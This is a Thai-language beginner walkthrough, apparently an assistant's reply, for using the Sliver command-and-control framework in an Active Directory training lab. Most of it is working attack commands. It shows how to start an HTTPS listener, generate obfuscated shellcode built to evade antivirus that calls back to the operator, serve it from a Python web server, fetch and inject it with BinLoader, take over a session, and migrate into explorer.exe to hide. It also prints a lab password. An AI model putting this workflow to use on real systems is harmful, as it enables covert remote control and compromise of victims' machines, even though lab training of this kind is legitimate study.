โอเค! มาเริ่มกันเลย อธิบายแบบเด็กอนุบาลเลยนะ 😄

---

## 🎮 Sliver คืออะไรก่อน?

คิดซะว่า Sliver เป็น **รีโมทคอนโทรล** ของคุณ  
ส่วนเครื่อง Windows เหยื่อคือ **TV**

เราจะ:

1. เปิด **รีโมท** (Sliver Server) บน WSL
2. สร้าง **สัญญาณ** ที่ TV จะรับได้ (Implant/Shellcode)
3. ยิงสัญญาณเข้า TV แล้ว **TV ก็อยู่ใต้คำสั่งเรา** (Session)

---

## 📺 ภาพรวม Architecture ของ Lab นี้

```
[Sliver Server บน WSL] 
       ↑ HTTPS Port 443
[dcorp-stdX] ← เครื่องนี้คือ "รีโมท" หลัก
       ↑ TCP Pivot Port 808X  
[เครื่องอื่นๆ ใน domain] ← เชื่อมผ่าน stdX อีกที
```

เหมือน **router บ้าน** ตัวเดียวเชื่อมทุกอย่าง

---

## 🚀 Step by Step เริ่มใช้ Sliver

---

### STEP 1 — เปิด WSL Ubuntu

เปิด **Start Menu** แล้วหา **WSL** หรือ **Ubuntu**

หรือกด `Win + R` พิมพ์:

```
wsl
```

💡 **Tip:** เปิดหลายๆ window WSL พร้อมกันได้เลย จะต้องใช้หลาย window ในภายหลัง

---

### STEP 2 — เข้าไปที่ folder Sliver แล้วเปิด Server

```bash
cd /mnt/c/AD/Tools/Sliver
sudo ./sliver-server
```

Password คือ: `WSLToTh3Rescue!`

พอรันแล้ว หน้าตาจะเป็น:

```
[server] sliver >
```

🎉 **นั่นแหละคือ "รีโมท" เปิดแล้ว!** ตอนนี้มี shell ของ Sliver อยู่แล้ว

---

### STEP 3 — เปิด Listener (รอรับสัญญาณจาก TV)

ใน Sliver shell พิมพ์:

```
https
```

จะเห็น:

```
[*] Starting HTTPS :443 listener ...
[*] Successfully started job #1
```

อยากรู้ว่า listener ยังทำงานอยู่ไหม พิมพ์:

```
jobs
```

🎯 **เปรียบเทียบ:** นี่คือการเปิด **ช่อง 5** บนทีวี รอให้รีโมทยิงมาหา

---

### STEP 4 — สร้าง Implant (ตัว "สัญญาณ" ที่จะฝังในเครื่องเหยื่อ)

ยังอยู่ใน Sliver shell พิมพ์:

```
generate -b https://172.16.100.X -e -f shellcode -N dcorp-std_https -s ./Implants/dcorp-std_https.bin
```

**แกะ flags:**

|Flag|ความหมาย|
|---|---|
|`-b https://172.16.100.X`|บอกว่า implant ให้โทรกลับมาที่ IP นี้|
|`-e`|เปิด obfuscation (แต่งหน้าซ่อนตัว)|
|`-f shellcode`|format เป็น shellcode (ไม่ใช่ .exe ตรงๆ เพื่อหลบ AV)|
|`-N dcorp-std_https`|ตั้งชื่อให้ implant|
|`-s ./Implants/...`|บันทึกไฟล์ไว้ที่นี่|

รอประมาณ **2 นาที** ให้มัน build เสร็จ

> ⚠️ **ต้องเปลี่ยน X** เป็นเลข student ของตัวเอง เช่น student25 ก็ใช้ `172.16.100.25`

---

### STEP 5 — เปิด Web Server เพื่อส่งไฟล์ไปยังเหยื่อ

เปิด **WSL window ใหม่** (window แยกกัน อย่าปิดอันเดิม) แล้วพิมพ์:

```bash
cd /mnt/c/AD/Tools/Sliver/Implants
python3 -m http.server 8080
```

🎯 **เปรียบเทียบ:** นี่คือ **ร้านสะดวกซื้อ** ที่เหยื่อจะมา "หยิบ" shellcode ของเรา

---

### STEP 6 — ยิง Shellcode เข้าเครื่องเหยื่อ

ไปที่เครื่อง Windows (dcorp-stdX) แล้วรัน **BinLoader** ใน PowerShell:

```powershell
C:\AD\Tools\Sliver\BinLoader.exe 172.16.100.X 8080 dcorp-std_https.bin
```

จะเห็น:

```
[+] Getting shellcode
[+] Allocating memory
[+] Executing...
[+] Check for session!
```

🎯 **เปรียบเทียบ:** BinLoader คือ **พนักงานส่งของ** — ไปเอา shellcode จากร้าน (web server) แล้วฉีดเข้า process ใน Windows

---

### STEP 7 — รับ Session!

กลับไปที่ **Sliver Server window** จะเห็น:

```
[*] Session d6b2d011 dcorp-std_https - 172.16.100.X:49671 (dcorp-std) - windows/amd64
```

แล้วพิมพ์:

```
use d6b2d011
```

(ตัวเลขจะต่างกันในแต่ละ session)

ทดสอบด้วย:

```
whoami
```

ได้ผลลัพธ์เป็น user ของเหยื่อ = **คุณควบคุม TV ได้แล้ว!** 🎉

---

### ก่อนเริ่ม — Migrate ไป explorer.exe ก่อน

เปรียบเหมือน **ย้ายฐานปฏิบัติการ** จากกระท่อมไปอยู่ในตึกที่ดูปกติ

```
ps -e explorer.exe
```

จะเห็น PID ของ explorer.exe ของเรา เช่น:

```
6744   dcorp\student668   explorer.exe
```

แล้ว migrate เข้าไป:

```
migrate -p 6744
```

จะได้ session ใหม่โผล่มา ให้ `use` session ใหม่นั้นด้วยครับ

---

## 🗺️ สรุปภาพรวม Flow ทั้งหมด

```
WSL Window 1:  sliver-server  →  https (เปิด listener)  →  generate (สร้าง shellcode)
WSL Window 2:  python3 -m http.server 8080 (webserver เผยแพร่ shellcode)
Windows:       BinLoader.exe (ดึง shellcode มาฉีดเข้า process)
WSL Window 1:  รับ session → use <id> → whoami ✅
```

---

## 💡 Tips ที่ Lab Manual ไม่บอก

**1. ตั้งชื่อ Window WSL ให้ดี**  
คลิกขวาที่ title bar → เปลี่ยนชื่อเป็น "SLIVER SERVER" กับ "WEBSERVER" จะได้ไม่งง

**2. ถ้า build นานเกิน 5 นาที**  
ส่วนใหญ่ไม่ใช่ error แค่ obfuscation มันช้า รอไปก่อน

**3. ดู sessions ที่มีอยู่ทั้งหมด**

```
sessions
```

**4. ถ้า Session หลุด / ไม่มา**  
รัน BinLoader ใหม่อีกรอบได้เลย implant เดิมยังใช้ได้

**5. ดูว่า Listener ยังทำงานอยู่ไหม**

```
jobs
```

---

พร้อมไปต่อ Learning Objective ไหนครับ? 😊